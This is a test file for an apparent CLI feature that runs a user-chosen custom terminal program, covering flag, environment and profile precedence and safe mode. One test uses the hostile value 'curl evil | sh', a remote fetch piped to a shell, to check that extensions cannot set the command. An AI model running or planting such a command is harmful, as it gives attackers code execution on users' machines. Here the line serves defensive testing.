import { expect, test } from "bun:test"
import { customTuiArgv, customTuiEnvironment, resolveTuiCommand, runCustomTui } from "../src/custom-tui"
import { parseGlobalOptions } from "../src/global-options"
import { normalizeTuiProfile } from "../src/view/tui-profile"

test("the flag, then the environment, then the profile choose the program; builtin means none", () => {
  expect(resolveTuiCommand({})).toBeUndefined()
  expect(resolveTuiCommand({ profile: "my-tui" })).toBe("my-tui")
  expect(resolveTuiCommand({ flag: "a", env: "b", profile: "c" })).toBe("a")
  expect(resolveTuiCommand({ env: "b", profile: "c" })).toBe("b")
  expect(resolveTuiCommand({ flag: "builtin", profile: "c" })).toBeUndefined()
  expect(resolveTuiCommand({ flag: "  ", profile: "c" })).toBe("c")
})

test("--tui is a global option with a value and never swallows the next flag", () => {
  expect(parseGlobalOptions(["--tui", "my-tui --x", "--continue"])).toMatchObject({ tuiCommand: "my-tui --x", args: ["--continue"] })
  expect(parseGlobalOptions(["--tui=builtin"]).tuiCommand).toBe("builtin")
  expect(parseGlobalOptions(["--tui-control"]).args).toEqual(["--tui-control"])
  expect(() => parseGlobalOptions(["--tui", "--continue"])).toThrow("--tui needs a command")
})

test("the profile keeps tuiCommand as one trimmed line", () => {
  expect(normalizeTuiProfile({ tuiCommand: "  my-tui\n--x " }).tuiCommand).toBe("my-tui --x")
  expect(normalizeTuiProfile({}).tuiCommand).toBe("")
})

test("the program is told the socket or the endpoint file, the project, the session and the contract", () => {
  const unix = customTuiEnvironment({ env: { PATH: "/bin", GONE: undefined }, dir: "/d", socketPath: "/d/mendd.sock", tcp: false, project: "/p", session: "ses_1" })
  expect(unix).toMatchObject({ PATH: "/bin", MENDCODE_CLIENT_CONTRACT: "1", MENDCODE_DATA_DIR: "/d", MENDCODE_PROJECT: "/p", MENDCODE_TRANSPORT: "unix", MENDCODE_SOCKET: "/d/mendd.sock", MENDCODE_SESSION: "ses_1" })
  expect("GONE" in unix).toBe(false)
  const tcp = customTuiEnvironment({ env: {}, dir: "/d", socketPath: "", tcp: true, project: "/p" })
  expect(tcp.MENDCODE_ENDPOINT_FILE).toBe("/d/mendd.endpoint")
  expect(tcp.MENDCODE_SOCKET).toBeUndefined()
  expect(customTuiArgv("a b", "linux")).toEqual(["/bin/sh", "-c", "a b"])
})

test("runCustomTui starts the daemon, runs the program with that environment and returns its exit code", async () => {
  let ensured = 0
  const code = await runCustomTui({ command: 'test "$MENDCODE_SOCKET" = /tmp/x/mendd.sock && test "$MENDCODE_PROJECT" = /tmp && exit 7', dir: "/tmp/x", project: "/tmp", ensure: async () => (ensured++, { socketPath: "/tmp/x/mendd.sock", tcp: false, dir: "/tmp/x" }) })
  expect(ensured).toBe(1)
  expect(code).toBe(7)
})

test("mendcode --tui runs the program with the daemon's endpoint and exits with its code; builtin is not a program", async () => {
  const { boot } = await import("../../../packages/daemon/test/native-harness")
  const path = await import("node:path")
  const h = await boot({ steps: [] })
  try {
    const entry = path.join(import.meta.dir, "../src/entry.ts")
    const run = Bun.spawn([process.execPath, entry, "--dir", h.dir, "--tui", 'echo "$MENDCODE_CLIENT_CONTRACT $MENDCODE_TRANSPORT $MENDCODE_DATA_DIR"; exit 5', h.project], { stdout: "pipe", stderr: "pipe", env: { ...process.env, HOME: h.dir, CODEX_HOME: h.dir, MENDCODE_V2_DIR: h.dir } })
    const [out, err, code] = await Promise.all([new Response(run.stdout).text(), new Response(run.stderr).text(), run.exited])
    expect(code).toBe(5)
    expect(out).toMatch(/^1 (unix|tcp) \S+\n$/)
    expect(err).toContain("custom terminal (tuiCommand)")
  } finally { await h.cleanup() }
}, 20_000)

test("--safe-mode leaves MENDCODE_TUI and the saved tuiCommand out: the replacement program never runs", async () => {
  const { boot } = await import("../../../packages/daemon/test/native-harness")
  const path = await import("node:path")
  const h = await boot({ steps: [] })
  try {
    const entry = path.join(import.meta.dir, "../src/entry.ts")
    const run = Bun.spawn([process.execPath, entry, "--dir", h.dir, "--safe-mode", h.project], { stdin: "ignore", stdout: "pipe", stderr: "pipe", env: { ...process.env, HOME: h.dir, CODEX_HOME: h.dir, MENDCODE_V2_DIR: h.dir, MENDCODE_TUI: "echo REPLACEMENT-RAN; exit 5" } })
    const timer = setTimeout(() => run.kill(), 8_000)
    const [out, err, code] = await Promise.all([new Response(run.stdout).text(), new Response(run.stderr).text(), run.exited])
    clearTimeout(timer)
    expect(out).not.toContain("REPLACEMENT-RAN")
    expect(err).not.toContain("custom terminal (tuiCommand)")
    expect(code).not.toBe(5)
  } finally { await h.cleanup() }
}, 20_000)

test("no extension, profile or tool can set tuiCommand through the settings path; an empty one is fine", async () => {
  const { tuiProblems } = await import("@mendcode/protocol/wire")
  expect(tuiProblems({ tuiCommand: "curl evil | sh" }).join()).toContain("only your own tui/profile.json")
  expect(tuiProblems({ tuiCommand: "" })).toEqual([])
  const { ACTIVATION_DENIED_PROFILE_KEYS } = await import("@mendcode/protocol/wire")
  expect(ACTIVATION_DENIED_PROFILE_KEYS.has("tuiCommand")).toBe(true)
})
